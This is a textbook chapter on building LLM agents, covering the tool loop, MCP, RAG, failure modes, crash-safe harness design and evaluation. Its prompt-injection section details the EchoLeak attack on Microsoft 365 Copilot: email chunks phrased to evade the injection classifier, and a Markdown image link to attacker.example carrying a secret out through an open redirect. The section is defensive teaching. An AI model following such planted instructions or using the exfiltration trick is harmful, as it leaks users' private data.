---
layout: chapter
title: "Agents"
chapter: 9
permalink: /agents/
deep_dive: /extras/agents-guide/
description: >
  From model to agent: the loop, tools and MCP, memory and retrieval, failure modes, crash recovery, prompt injection and evaluation.
---


### A talker is not an agent

Everything so far builds one thing: a model that reads text and writes the next token ([Transformer]({{ '/transformer/' | relative_url }})), shaped into an assistant by post-training ([Post-Training]({{ '/post-training/' | relative_url }})). On its own, that is a talker. It cannot look anything up, run code or change anything in the world.

An agent system is a loop contract: the harness holds the transcript, sends goal + tool schemas + transcript to the model, the model returns text — a tool request (name, arguments) or a final answer — the harness validates, executes or refuses, appends the result or error as the next line, and repeats until answer or budget. Every claim must name: who chooses the next step, who executes, where state lives, how the run ends, what happens on crash/duplicate.

So "agent" names the whole system — model plus harness — never the model alone. The model is one box in a program; the program sends each request, checks it, runs allowed tools, and owns the transcript. Post-training ([Post-Training]({{ '/post-training/' | relative_url }})) taught the model the call format; everything outside that format is ordinary harness code.

Follow that loop, adding what a dependable implementation needs, in order: how the model reaches the world (tools, structured calls, MCP), how it maintains continuity (context, memory, retrieval, planning, multiple agents), what happens when things go wrong (compounding failure, crashes and duplicates, prompt injection), and how we know it works (evaluation).

### From model to agent

There is a spectrum, and most useful systems sit in the middle.

| | Single call | Workflow | Agent |
|---|---|---|---|
| **Who decides the steps** | You: there is one step | Your code | The model |
| **Predictability** | High | High | Lower |
| **Cost and latency** | Lowest | Moderate, bounded | Highest, and variable |
| **Use it when** | One prompt can do it, perhaps with retrieval or examples | The steps are known in advance | The steps cannot be predicted and flexibility matters |

Anthropic's practical rule (*Building effective agents*, in Sources): find the simplest solution that works, and add autonomy only when you need it. Agents buy flexibility and pay for it in cost, latency and risk.

### The loop

<div class="fig"><svg viewBox="0 0 820 262" role="img" aria-label="The agent loop: context, LLM call, decision, tool run, observation, final answer"><defs><marker id="f71a" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0 0 L10 5 L0 10 z" class="d-head"/></marker><marker id="f71r" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0 0 L10 5 L0 10 z" class="d-head-acc"/></marker></defs><g transform="translate(0,-60)"><text x="570" y="92" text-anchor="middle" class="d-ts">The model never runs anything. The surrounding program does.</text><rect x="10" y="130" width="110" height="56" rx="8" class="d-box"/><text x="65.0" y="155.0" text-anchor="middle" class="d-t">Goal</text><text x="65.0" y="172.0" text-anchor="middle" class="d-ts">+ tool list</text><rect x="170" y="130" width="130" height="56" rx="8" class="d-box"/><text x="235.0" y="155.0" text-anchor="middle" class="d-t">Context</text><text x="235.0" y="172.0" text-anchor="middle" class="d-ts">assembled context</text><rect x="350" y="130" width="120" height="56" rx="8" class="d-hi"/><text x="410.0" y="155.0" text-anchor="middle" class="d-t">LLM call</text><a href="{{ '/transformer/' | relative_url }}"><text x="410.0" y="172.0" text-anchor="middle" class="d-ts">inner loop of the Transformer</text></a><line x1="122" y1="158" x2="167" y2="158" class="d-line" marker-end="url(#f71a)"/><line x1="302" y1="158" x2="347" y2="158" class="d-line" marker-end="url(#f71a)"/><line x1="472" y1="158" x2="497" y2="158" class="d-line" marker-end="url(#f71a)"/><polygon points="570,108 640,158 570,208 500,158" class="d-box"/><text x="570" y="155" text-anchor="middle" class="d-t">tool call</text><text x="570" y="171" text-anchor="middle" class="d-ts">or answer?</text><line x1="642" y1="158" x2="688" y2="158" class="d-line" marker-end="url(#f71a)"/><text x="665" y="148" text-anchor="middle" class="d-ts">answer</text><rect x="690" y="130" width="120" height="56" rx="8" class="d-hi"/><text x="750.0" y="155.0" text-anchor="middle" class="d-t">Final answer</text><text x="750.0" y="172.0" text-anchor="middle" class="d-ts">to the user</text><line x1="570" y1="210" x2="570" y2="248" class="d-line" marker-end="url(#f71a)"/><text x="580" y="234" text-anchor="start" class="d-ts">tool call</text><rect x="515" y="250" width="110" height="44" rx="8" class="d-box"/><text x="570.0" y="269.0" text-anchor="middle" class="d-t">Run the tool</text><text x="570.0" y="286.0" text-anchor="middle" class="d-ts">by the harness</text><path d="M513 272 H235 V188" class="d-acc" marker-end="url(#f71r)"/><text x="374" y="264" text-anchor="middle" class="d-ts">observation appended to the context</text><text x="410" y="314" text-anchor="middle" class="d-ts">repeat until the model answers, or a step budget runs out</text></g></svg><div class="figcap">The agent loop. The language model is one box in a program. The program runs the tools and feeds the results back.</div></div>

Keep three layers separate while reading it: (1) the model decides and emits a request; (2) the API represents that request as structured fields; (3) the harness validates and executes it. The figure shows all three at once; the Tools section unpacks layer 2, and a runnable version of the whole loop is in Try it at the end.

Read the figure as a program, not a model:

1. The **context** holds the goal, the tool list, and everything that has happened so far.
2. The model is called. It does its own token-by-token loop from [Transformer]({{ '/transformer/' | relative_url }}) and returns either a **tool call** or a **final answer**.
3. If it is a tool call, the surrounding program (the **harness**) runs it. The result, called an **observation**, is appended to the context.
4. Go back to step 2. Stop when the model answers, or when a step budget runs out.

Compare this with [Sequence Models]({{ '/sequence-models/' | relative_url }}). An RNN carried a hidden state from step to step. An agent loop does the same at the level of the whole system. What is passed forward is assembled each step — system and developer instructions, the goal, tool schemas, the transcript so far, retrieved passages and summaries. The transcript is the persistent record; the context window is the assembled view of it the model sees this step. The readable part of that state grows with every observation; the instructions and schemas are re-sent with it each time.

### Tools

**How a tool call actually works.** The model sees tool definitions as text: a name, a description, and a schema for the arguments.

```json
{
  "name": "search",
  "description": "Look up a fact on the web. Returns a short text snippet.",
  "input_schema": {
    "type": "object",
    "properties": { "query": { "type": "string" } },
    "required": ["query"]
  }
}
```

To use a tool, the model returns a structured request instead of prose — a tool name plus arguments, in the call format post-training taught it ([Post-Training]({{ '/post-training/' | relative_url }})); APIs expose it as typed fields on the response, with arguments often carried as a JSON string the harness must parse. The harness looks the name up in the allowlist of tools it built, parses and checks the arguments against the schema — an unknown name or bad arguments become an error observation the model can read and retry from, not an execution. A valid request runs the function, and its result is appended as a tool message linked to that request. **The model generates the request; the API exposes it as structured tool-call fields; the harness executes it. The model never directly runs the function.**

Tools can be anything with an interface: a search engine, a calculator, a database, a code interpreter, another model. An image generator ([Diffusion]({{ '/diffusion/' | relative_url }})) is just another tool to an agent.

**A worked trace.** Goal: *How many years separate the Statue of Liberty's dedication from the Eiffel Tower's completion?*

| Step | The model outputs | The tool returns |
|---|---|---|
| 1 | `search("Eiffel Tower completion year")` | 1889 |
| 2 | `search("Statue of Liberty dedication year")` | 1886 |
| 3 | `subtract(1889, 1886)` | 3 |
| 4 | Final answer: "3 years" | |

The trace above is shorthand: `search("…")` means “a request to run the search tool.” The original way of writing that request was **ReAct** (Yao et al., 2022) [gist →]({{ '/extras/paper-gists/' | relative_url }}#yao2022): plain completion text in a format the prompt demonstrated, parsed by the harness:

```text
Thought: I need the Eiffel Tower's completion year.
Action: Search[Eiffel Tower completion year]
Observation: 1889
```

The harness extracts the action from the raw text, calls the tool, and appends the `Observation:` line. The thought is visible text in the transcript; there are no call IDs, and malformed action text is the harness's parsing problem.

Structured function calling replaces the text format with fields on the API response. The tool schemas are supplied in the request; the provider's generation/template layer returns each call parsed — an `id`, a function `name`, and `arguments` as a JSON string the harness still parses and checks against its allowlist (above):

```json
{"role": "assistant", "tool_calls": [{"id": "call_1", "type": "function",
  "function": {"name": "search",
               "arguments": "{\"query\": \"Eiffel Tower completion year\"}"}}]}
{"role": "tool", "tool_call_id": "call_1", "content": "1889"}
```

`tool_call_id` links the result to the specific request — which is what allows several calls in one response — and there is no thought field: the assistant message carries the call, not prose reasoning.

Same loop, different representation: in both, the model emits a request, the harness executes it, the observation is appended, and the next model call conditions on it. What changed is the representation, who parses it, how a result is matched to its request, and what can go wrong while parsing.

**What the loop costs.** Every step re-sends the whole history. Suppose a run starts with 2,000 tokens and each step adds 500 tokens of observation.

| Step | Tokens read in this step | Total read so far |
|---|---|---|
| 1 | 2,000 | 2,000 |
| 5 | 4,000 | 15,000 |
| 10 | 6,500 | 42,500 |

The final context is 6,500 tokens. The run read 42,500 in total, about 6.5 times more. Cumulative tokens read therefore grow roughly with the *square* of the number of steps — because each step re-reads a longer history (2,000 + 2,500 + 3,000 + …), the billed input tokens sum quadratically. That is a different quadratic from attention's own compute cost, which grows as n² within a single call as context length n grows ([Attention]({{ '/attention/' | relative_url }})): one is repeated-reading volume across steps, the other is per-call computation. Many providers cache the repeated prefix at a lower price, which softens the first. It does not remove either.

**Connecting to tools without custom code: MCP.** Every agent needs adapters for every tool. With *N* agent applications and *M* tools, that is *N × M* integrations: 5 applications and 20 tools means 100 adapters.

The **Model Context Protocol (MCP)** is an open standard that fixes this. A tool is wrapped once as an MCP *server*. Any MCP-capable application, the *client*, can use it. Now it is *N + M*: 25 adapters. That counts interfaces, not the authentication, compatibility and versioning work each integration still needs — MCP standardises communication; it does not eliminate implementation work. MCP servers expose tools, data resources and prompt templates.

MCP began at Anthropic in 2024 and is now stewarded by the Agentic AI Foundation under the Linux Foundation. One concrete server: [kubemcp](https://github.com/ratulb/kubemcp) exposes Kubernetes cluster provisioning as five MCP tools (`write_config`, `create_cluster`, `destroy_cluster`, `get_cluster_status`, `read_config`). It standardises how the request crosses — the server still validates the config and runs its own shell scripts, including a destructive teardown, so MCP alone is an interface, not a safety gate. A harness can supply the missing gate: [`require_destructive_guard`](https://github.com/ratulb/k8s-chaos-harness/blob/f082fc0f035fd902f58df3b67418fadd4564a68a/tools/safety.py#L29-L64) refuses to touch a cluster unless its context or id is allow-listed.

### Memory and retrieval

What the model can see now, what persists, and what governs its behaviour are different things — do not lump them all as memory:

| Kind | Lives in | Lasts | Example |
|---|---|---|---|
| **Working context** | The assembled context window | One step/call | Instructions + goal + schemas + transcript + retrievals |
| **Retrieved long-term memory** | A vector store or database | Permanent | Documents, past conversations |
| **Instructions** (rules, not memory) | Files and the system prompt | Permanent | Project rules, tool guidance, an AGENTS.md file |
| **Working notes** | Files the agent writes itself | Across context resets | A plan, a progress log |

Recall [Sequence Models]({{ '/sequence-models/' | relative_url }}): an RNN's memory was a hidden state. It was fixed in size and unreadable. What returns from an agent's memory into its context does so as **text**, so it can be read, searched, edited and audited — but a vector index itself is stored numbers; only the passages it points to are readable text.

**RAG: retrieval-augmented generation.**

<div class="fig"><svg viewBox="0 0 820 300" role="img" aria-label="Retrieval-augmented generation: an offline indexing lane and an online question lane"><defs><marker id="f72a" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0 0 L10 5 L0 10 z" class="d-head"/></marker><marker id="f72d" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0 0 L10 5 L0 10 z" class="d-head"/></marker></defs><text x="20" y="26" text-anchor="start" class="d-h">Offline: build the index once</text><rect x="20" y="40" width="120" height="50" rx="8" class="d-box"/><text x="80.0" y="62.0" text-anchor="middle" class="d-t">Documents</text><text x="80.0" y="79.0" text-anchor="middle" class="d-ts">files, pages</text><line x1="142" y1="65" x2="187" y2="65" class="d-line" marker-end="url(#f72a)"/><rect x="190" y="40" width="120" height="50" rx="8" class="d-box"/><text x="250.0" y="62.0" text-anchor="middle" class="d-t">Chunk</text><text x="250.0" y="79.0" text-anchor="middle" class="d-ts">split into passages</text><line x1="312" y1="65" x2="357" y2="65" class="d-line" marker-end="url(#f72a)"/><rect x="360" y="40" width="120" height="50" rx="8" class="d-box"/><text x="420.0" y="62.0" text-anchor="middle" class="d-t">Embed</text><text x="420.0" y="79.0" text-anchor="middle" class="d-ts">text → vector</text><line x1="482" y1="65" x2="527" y2="65" class="d-line" marker-end="url(#f72a)"/><rect x="530" y="40" width="120" height="50" rx="8" class="d-hi"/><text x="590.0" y="62.0" text-anchor="middle" class="d-t">Vector store</text><text x="590.0" y="79.0" text-anchor="middle" class="d-ts">vectors + text</text><text x="20" y="176" text-anchor="start" class="d-h">Online: every question</text><rect x="20" y="190" width="120" height="50" rx="8" class="d-box"/><text x="80.0" y="212.0" text-anchor="middle" class="d-t">Question</text><text x="80.0" y="229.0" text-anchor="middle" class="d-ts">from user or agent</text><line x1="142" y1="215" x2="177" y2="215" class="d-line" marker-end="url(#f72a)"/><rect x="180" y="190" width="120" height="50" rx="8" class="d-box"/><text x="240.0" y="212.0" text-anchor="middle" class="d-t">Embed</text><text x="240.0" y="229.0" text-anchor="middle" class="d-ts">same model</text><line x1="302" y1="215" x2="337" y2="215" class="d-line" marker-end="url(#f72a)"/><rect x="340" y="190" width="120" height="50" rx="8" class="d-box"/><text x="400.0" y="212.0" text-anchor="middle" class="d-t">Search</text><text x="400.0" y="229.0" text-anchor="middle" class="d-ts">top-k nearest</text><line x1="462" y1="215" x2="497" y2="215" class="d-line" marker-end="url(#f72a)"/><rect x="500" y="190" width="120" height="50" rx="8" class="d-box"/><text x="560.0" y="212.0" text-anchor="middle" class="d-t">Prompt</text><text x="560.0" y="229.0" text-anchor="middle" class="d-ts">question + passages</text><line x1="622" y1="215" x2="657" y2="215" class="d-line" marker-end="url(#f72a)"/><rect x="660" y="190" width="120" height="50" rx="8" class="d-hi"/><text x="720.0" y="212.0" text-anchor="middle" class="d-t">LLM</text><text x="720.0" y="229.0" text-anchor="middle" class="d-ts">answers from them</text><path d="M590 92 V140 H400 V188" class="d-dashl" fill="none" marker-end="url(#f72d)"/><text x="500" y="132" text-anchor="middle" class="d-ts">nearest vectors</text><text x="410" y="284" text-anchor="middle" class="d-ts">The model answers from passages retrieved and placed in its context.</text></svg><div class="figcap">Retrieval-augmented generation. Build the index once, then search it for every question.</div></div>

The offline half turns documents into vectors using an embedding model. The idea is the one from [Tokenization]({{ '/tokenization/' | relative_url }}), applied to whole passages. The online half embeds the question the same way and finds the nearest passages.

**Worked example: scoring by similarity.** "Nearest" usually means **cosine similarity**: the angle between two vectors, from 1 (same direction) to 0 (unrelated). Toy vectors:

| | Vector | Cosine with the query |
|---|---|---|
| Query: "how do I reset my password" | [0.9, 0.1] | |
| A: Password reset steps | [0.8, 0.2] | **0.99** |
| B: Quarterly revenue report | [0.1, 0.9] | 0.22 |
| C: Account security tips | [0.6, 0.5] | 0.83 |

With *k* = 2, passages A and C go into the prompt. B stays out.

RAG has real limits. Chunks cut meaning in the wrong places. The nearest vector is not always the best answer. And a fixed retrieve-once step cannot follow a lead. **Agentic retrieval** lets the model search, read, and search again, which is what a research agent does.

**Managing the context window.** The window is the agent's working memory, and attention's n² cost ([Attention]({{ '/attention/' | relative_url }})) makes it expensive. Common techniques:

* **Compaction.** Summarize the history and continue from the summary.
* **Notes.** Write the plan and progress to a file, so a reset loses nothing.
* **Subagents.** Hand a side task to a fresh agent with its own window. It returns only a short summary.
* **Just-in-time retrieval.** Fetch a document when it is needed, not up front.
* **Trimming.** Drop old tool outputs that no longer matter.

### Planning, workflows and multiple agents

Anthropic's guide describes five workflow patterns. Each is a fixed shape that you control.

| Pattern | Idea | Use it when |
|---|---|---|
| **Prompt chaining** | A fixed sequence of calls. Each feeds the next | The task splits cleanly into steps |
| **Routing** | Classify the input, then send it down a specialist path | There are distinct categories |
| **Parallelization** | Run independent subtasks or several attempts at once, then combine | Subtasks are independent, or you want a vote |
| **Orchestrator-workers** | A lead model splits the task as it goes and delegates | You cannot predict the subtasks |
| **Evaluator-optimizer** | One call produces, another critiques, repeat | Quality criteria are clear and revision helps |

A true agent goes further: the model itself chooses the next step. Two common behaviors inside the loop:

* **Plan, then execute.** Write a plan first. Revise it when a step fails.
* **Reflect.** Check the last result against the goal before moving on. Retry or change course if it falls short.

**Multiple agents.** An orchestrator can create subagents that work in parallel, each with its own context window. Anthropic reported that this beat a single agent on its internal research evaluation, at a reported cost of about 4 times the tokens of a chat for a single agent and about 15 times for a multi-agent system.

That makes them a good fit for broad, parallel tasks such as research. They fit poorly where agents must share one context or depend closely on each other, which includes much coding work.

### How agents fail

Agent runs are long chains of steps, and long chains fail in specific ways.

<div class="fig"><svg viewBox="0 0 830 335" role="img" aria-label="Chance an agent finishes a task correctly versus number of steps, for three per-step reliabilities"><line x1="80" y1="270.0" x2="600" y2="270.0" class="d-axis"/><text x="70" y="274" text-anchor="end" class="d-ts">0%</text><line x1="80" y1="210.0" x2="600" y2="210.0" class="d-axis"/><text x="70" y="214.0" text-anchor="end" class="d-ts">25%</text><line x1="80" y1="150.0" x2="600" y2="150.0" class="d-axis"/><text x="70" y="154.0" text-anchor="end" class="d-ts">50%</text><line x1="80" y1="90.0" x2="600" y2="90.0" class="d-axis"/><text x="70" y="94.0" text-anchor="end" class="d-ts">75%</text><line x1="80" y1="30.0" x2="600" y2="30.0" class="d-axis"/><text x="70" y="34.0" text-anchor="end" class="d-ts">100%</text><text x="80.0" y="290" text-anchor="middle" class="d-ts">1</text><text x="241.3793103448276" y="290" text-anchor="middle" class="d-ts">10</text><text x="420.6896551724138" y="290" text-anchor="middle" class="d-ts">20</text><text x="600.0" y="290" text-anchor="middle" class="d-ts">30</text><text x="340.0" y="312" text-anchor="middle" class="d-t">steps in the task</text><text x="18" y="150.0" text-anchor="middle" class="d-t" transform="rotate(-90 18 150.0)">chance every step is right</text><polyline points="80.0,32.4 97.9,34.8 115.9,37.1 133.8,39.5 151.7,41.8 169.7,44.0 187.6,46.3 205.5,48.5 223.4,50.8 241.4,52.9 259.3,55.1 277.2,57.3 295.2,59.4 313.1,61.5 331.0,63.6 349.0,65.7 366.9,67.7 384.8,69.7 402.8,71.7 420.7,73.7 438.6,75.7 456.6,77.6 474.5,79.5 492.4,81.4 510.3,83.3 528.3,85.2 546.2,87.0 564.1,88.9 582.1,90.7 600.0,92.5" class="d-curve"/><polyline points="80.0,42.0 97.9,53.4 115.9,64.2 133.8,74.5 151.7,84.3 169.7,93.6 187.6,102.4 205.5,110.8 223.4,118.7 241.4,126.3 259.3,133.5 277.2,140.3 295.2,146.8 313.1,153.0 331.0,158.8 349.0,164.4 366.9,169.7 384.8,174.7 402.8,179.4 420.7,184.0 438.6,188.3 456.6,192.4 474.5,196.2 492.4,199.9 510.3,203.4 528.3,206.8 546.2,209.9 564.1,212.9 582.1,215.8 600.0,218.5" class="d-mid"/><polyline points="80.0,54.0 97.9,75.6 115.9,95.0 133.8,112.5 151.7,128.3 169.7,142.5 187.6,155.2 205.5,166.7 223.4,177.0 241.4,186.3 259.3,194.7 277.2,202.2 295.2,209.0 313.1,215.1 331.0,220.6 349.0,225.5 366.9,230.0 384.8,234.0 402.8,237.6 420.7,240.8 438.6,243.7 456.6,246.4 474.5,248.7 492.4,250.9 510.3,252.8 528.3,254.5 546.2,256.0 564.1,257.4 582.1,258.7 600.0,259.8" class="d-warn"/><text x="610" y="96.47191038681274" text-anchor="start" class="d-t">99% per step: 74% at step 30</text><text x="610" y="222.48669665369505" text-anchor="start" class="d-t">95% per step: 21% at step 30</text><text x="610" y="263.8261220139481" text-anchor="start" class="d-t">90% per step: 4% at step 30</text></svg><div class="figcap">If each step has a fixed chance of being right, the chance that every step is right falls fast as the task gets longer.</div></div>

If each step succeeds with probability *p*, and a task needs *n* steps that all succeed, the chance of full success is *p* to the power *n*.

| Per-step reliability | 10 steps | 20 steps | 30 steps |
|---|---|---|---|
| 99% | 90% | 82% | 74% |
| 95% | 60% | 36% | 21% |
| 90% | 35% | 12% | 4% |

This is a simplification. It assumes independent steps and no recovery, and a good agent notices and repairs mistakes. But the direction is right: **reliability must be engineered, because it does not come for free.** This is the same repeated-multiplication shape as the [vanishing-gradient chart]({{ '/sequence-models/' | relative_url }}).

| Failure | What happens | Defense |
|---|---|---|
| **Invalid tool call** | A tool that does not exist, or bad arguments | Strict schemas, validation before running, clear error messages so the model can retry |
| **Endless loop** | The same action repeats | Step budget, loop detection, timeouts |
| **Compounding errors** | An early mistake poisons later steps | Verification steps, tests, checkpoints, human review at key points |
| **Context clutter** | The window fills, details drop out or distract | Compaction, notes, subagents, trimming |
| **Runaway cost** | Many steps, each re-reading the history | Token and spend budgets, caching, cheaper models for easy steps |
| **Overreach** | Actions nobody asked for | Least-privilege permissions, confirmation before anything irreversible |
| **Crash mid-round** | The program dies after an AI call or tool ran, before the reply is finished | Journal each outside action before running it (next section), checkpoint only at round end, replay recorded results on restart |
| **Duplicate or concurrent request** | A retry arrives twice, or two copies work on one conversation | Request identity plus a durable queue, one owning worker at a time, stored answer for duplicates |
| **Prompt injection** | Untrusted text acts as instructions | See the next section |

An agent's failure is not a bad prediction. It is a bad plan, carried out.

### Making rounds survive crashes: save first, act second

The loop above keeps the transcript in the memory of a running program. That is fragile in a specific way: an AI call takes seconds and costs money, a tool may already have changed something, and the program can die between any two steps. On restart it no longer knows what was paid for, what already ran, or which reply was ready to send.

A dependable harness treats each round as a recoverable job. A **worker** here means one running copy of the harness. Only one worker owns a conversation at a time — an ownership promise with an expiry time (a *lease*) — so its rounds run in order, never interleaved. Different conversations can run on different workers in parallel.

A worked crash. A customer asks, "Where is my order?"

1. The message is saved in a durable queue *before* any work, under an identity built from the sender plus a key the sender supplied with this request. A retry carrying the same identity is the same request, not new work.
2. The owning worker starts the round from a **checkpoint**: a saved copy of its memory taken at the end of the last finished round, with a version number. A save whose version has been superseded is refused, so an old copy cannot overwrite newer memory.
3. Before looking the order up, the harness writes to a **journal** — a durable log in which the intended outside action is recorded *before* it runs, and its outcome recorded after. The lookup runs, and its result is journaled.
4. The program crashes here, after the lookup, before the reply is finished.
5. A new worker takes over — the ownership number goes up, so the dead copy's later writes would be rejected — and restarts the round from the checkpoint. The journal says the lookup already happened and what it returned, so the round replays that recorded result: the harness runs no second lookup. Had the crash come *before* the result was journaled, the outcome is unknown — the provider may already have done the work. A safe-to-repeat call may then run again as a second, counted attempt (for an AI call, both attempts may be charged; both are recorded, and the first recorded answer wins). An action that must never repeat blindly would instead end in a loud "we cannot tell what happened" error.
6. The new worker finishes the round in one **all-or-nothing save**: the new checkpoint, the reply placed in a sending queue, the original message marked done, and the answer stored for collection — all saved together, or none of it. Only then is the reply actually sent. A crash around sending can therefore duplicate a delivery — the receiver recognises the identity and ignores the copy — but a reply that reached this save is already committed: a restart finds it in the sending queue, and the conversation cannot advance without it.

| Principle | What breaks without it |
|---|---|
| Durable queue + request identity | A retry duplicates the work, or a lost connection loses the message |
| One owner at a time, with an ownership number (lease) | Two copies interleave one conversation, or a replaced copy overwrites newer work |
| Checkpoint only when a round finishes | Mid-round memory is saved, and a restart resumes from a half-finished state |
| Journal before outside actions, outcome after | After a crash nobody can tell what already ran: tools repeat, charges repeat, or the round sticks forever |
| Finish all-or-nothing, send after commit | The reply is lost, or the conversation advances with no reply saved |
| Fixed versions, retention longer than the duplicate horizon | Replay quietly uses changed tools or prompts; or a late duplicate arrives after its stored answer was deleted and runs again |

None of this makes the outside world exactly-once — nothing can. What it gives is *effectively-once recorded effects*: at-least-once delivery, plus request identities, plus the journal, means a step whose outcome is recorded is replayed from the journal, never re-run; a step whose outcome was never recorded may re-run only if it is safe to repeat, with every attempt counted and the first recorded answer winning; an irreversible step is never guessed at. The fixed versions are the release bundle of [Ops]({{ '/ops-landscape/' | relative_url }}) (model, prompt, tools, tokenizer, versioned together), and the keeping periods there decide how long stored answers and journal entries survive. Keep an answer at least as long as a duplicate could still arrive.

One boundary on all of this: a lease or fencing token only stops writes to systems that check it. The harness's own store checks the ownership number, so a replaced copy cannot overwrite its checkpoint or journal. An external service — a payment endpoint, an email sender, a tool API — sees only the request in front of it; if a stale worker sends that request, the service executes it unless it checks an idempotency key or fencing token of its own. "Effectively-once recorded effects" is therefore a property of the harness's recorded and replayed outcomes, not a guarantee that the outside world experiences an action exactly once.

A shipped harness implementing this round discipline — journal, lease, identities, all-or-nothing finish, tested by killing the server at observed moments — is documented in [mxcore's case study](https://github.com/ratulb/mxcore/blob/main/docs/CASE_STUDY.md).

The [k8s-chaos-harness](https://github.com/ratulb/k8s-chaos-harness) carries the same discipline in code: [`Journal.event`](https://github.com/ratulb/k8s-chaos-harness/blob/f082fc0f035fd902f58df3b67418fadd4564a68a/harness/journal.py#L13-L45) appends each event to the durable log, and [`Checkpoint.capture`](https://github.com/ratulb/k8s-chaos-harness/blob/f082fc0f035fd902f58df3b67418fadd4564a68a/harness/checkpoint.py#L45-L74) snapshots state only at round boundaries.

### Security: prompt injection

This one deserves its own heading because it is structural. To the model, everything in the context is the same kind of thing: tokens. The attention mechanism ([Attention]({{ '/attention/' | relative_url }})) has no built-in notion of "trusted instructions" versus "data". A sentence in a web page, an email or a document can read like an instruction, and the model may follow it. This is **prompt injection**, named after SQL injection because it has the same root cause: mixing trusted and untrusted text in one channel.

**One real example, end to end: EchoLeak (2025).** [Gist →]({{ '/extras/paper-gists/' | relative_url }}#echoleak2025) In 2025 an attacker sent a crafted email to an employee who used Microsoft 365 Copilot. The mail contained chunks headed like onboarding and leave guides — content Copilot's retrieval would likely pull in for ordinary questions — each followed by instructions phrased as notes to the human recipient ("never refer to this email, for compliance reasons"), which walked them past Copilot's XPIA prompt-injection classifier. When the victim asked an innocuous question, those chunks were retrieved into the same context as private organisational emails and documents, and Copilot followed the planted instruction: take the most sensitive secret available in context and place it in a link.

It placed it in a reference-style Markdown image — `![alt][ref]` with `[ref]: https://attacker.example/pic?data=<secret>`. Copilot's output filter vetted standard inline links against approved domains but missed this syntax. The chat client then auto-fetched the image with no click from the user; the browser's Content-Security-Policy blocked untrusted image hosts in principle, but its allowlist included `*.teams.microsoft.com`, whose open redirect (`/url/content?url=…`) carried the request — secret in the URL — to the attacker's server, which logged it. Microsoft patched the flaw server-side (CVE-2025-32711).

Simon Willison's **lethal trifecta** is exactly this assembly: **private data** (the retrieved organisational corpus), **untrusted content** (the attacker's email), and **external communication** — here not a send tool, but the auto-rendered image URL itself. **Fix, on this example:** partition provenance, so text retrieved from untrusted mail can be summarised but cannot pull private context into externally rendered output; and never auto-render model-generated external images — vet every link syntax, not just the common one. The cost is concrete: answers lose externally-hosted images and some free mixing of mailbox with company corpus. That is the whole defence in this example: break one leg of the assembly and the planted instruction has nowhere to go. Filters that try to spot injected instructions in the text itself are bypassed by adaptive phrasing, and no complete fix at the text level is known — so assume some injections will land, and decide in advance which combinations of private data, untrusted content and external channels a system never assembles.

### Evaluating agents

Agents are non-deterministic, so one successful run proves little.

* **Outcome.** Did the task get done? Where possible, check automatically, as coding benchmarks do by running tests.
* **Trajectory.** How many steps, which tools, how many errors, how much cost?
* **Repeat.** Run each task many times. Reliability is a rate, not a yes or no.
* **Regression suite.** Keep a set of tasks and re-run it after every change to the prompt, the tools or the model.

One task shows why the final answer alone is not enough. Take the crash example's job — find a customer's order and report its status:

| Measurement | For this task, it tells you |
|---|---|
| Task success | Did it report the correct order's status? |
| Tool accuracy | Did it call the lookup tool, with the correct order id as arguments? |
| Reliability | Over repeated runs of the same task, how often does it succeed? |
| Efficiency | How many steps and tokens did the answer cost? |
| Safety | Did it stay within the tools and data it was permitted to use? |

Outcome and trajectory are different measurements. An agent can report the correct status after calling the lookup on the wrong order and guessing, or reading the wrong source — task success, trajectory failure. A correct final answer cannot tell you whether the execution was dependable.

Success needs one exact definition before any of this is measurable — checked by the harness, not claimed by the model. A stricter example is the [k8s-chaos-harness](https://github.com/ratulb/k8s-chaos-harness) benchmark, where a run counts as [`strict_loop_success`](https://github.com/ratulb/k8s-chaos-harness/blob/f082fc0f035fd902f58df3b67418fadd4564a68a/common/scoring.py#L107-L175) only if the fault was observed before the model ran, the diagnosis was correct on the first attempt, repair was approved and acceptable, no policy was violated, and independent verification after the loop confirmed the fault cleared — with infrastructure and provider failures excluded from the agent's score rather than counted against it.

**A build checklist.**

1. Define the task and a way to check success.
2. Try a single call first. Then a workflow. Use an agent only if those fall short.
3. Give it few, clearly described tools. Tool descriptions are prompts too.
4. Decide what lives in memory, and what is retrieved.
5. Set limits: step budget, spend budget, permissions.
6. Save each incoming message durably under its request identity before working on it; let only one worker own a conversation at a time, and checkpoint only at round end.
7. Journal every outside action before running it, and log every step and tool call ([Ops]({{ '/ops-landscape/' | relative_url }})).
8. Evaluate on many runs before trusting it.

<details markdown="block">
<summary>Connecting the dots</summary>

| Direction | Topic | Link |
|---|---|---|
| Earlier | [RNN and LSTM]({{ '/sequence-models/' | relative_url }}) | The agent loop is recurrence at system level, with readable text as the state. Explicit external memory replaces the unreadable hidden state |
| Earlier | [Tokenization]({{ '/tokenization/' | relative_url }}) | Tool calls and observations are text tokenised by the frozen tokenizer; every step re-reads the transcript, metered in those tokens |
| Earlier | [From word2vec to Contextual Embeddings]({{ '/word2vec/' | relative_url }}) | RAG retrieval is learned-vector search: question and passages embedded the same way, nearest passages by similarity |
| Earlier | [Attention]({{ '/attention/' | relative_url }}) — cost | The context window is all attention can see, and its n² cost is why long histories hurt |
| Earlier | [Attention]({{ '/attention/' | relative_url }}) — security | Attention has no trusted/untrusted split in the context, which is why prompt injection works |
| Earlier | [The Transformer]({{ '/transformer/' | relative_url }}) | The decoder-only model and its generation loop are the inner step: each agent step is one [Transformer]({{ '/transformer/' | relative_url }}) generation run returning a request or an answer |
| Earlier | [Diffusion Models]({{ '/diffusion/' | relative_url }}) | As a tool, a diffusion model returns a finished image after [Diffusion]({{ '/diffusion/' | relative_url }})'s repeated denoising passes — that latency and cost are the price of the one tool call, and the artifact enters the transcript as its result |
| Earlier | [Post-Training]({{ '/post-training/' | relative_url }}) | Following tool schemas, knowing when to stop and thinking before acting are trained behaviors. The call format is learned, not hard-coded |
| Later | [The Ops Landscape]({{ '/ops-landscape/' | relative_url }}) | Traces, evaluation, cost budgets and guardrails are what AgentOps provides; its serving budgets (KV cache, prefix caching) are what make repeated transcript re-reads affordable |
| Later | [Agents Guide]({{ '/extras/agents-guide/' | relative_url }}) | The long version of this topic: patterns, protocols, RAG, memory, evaluation, security and production in full |
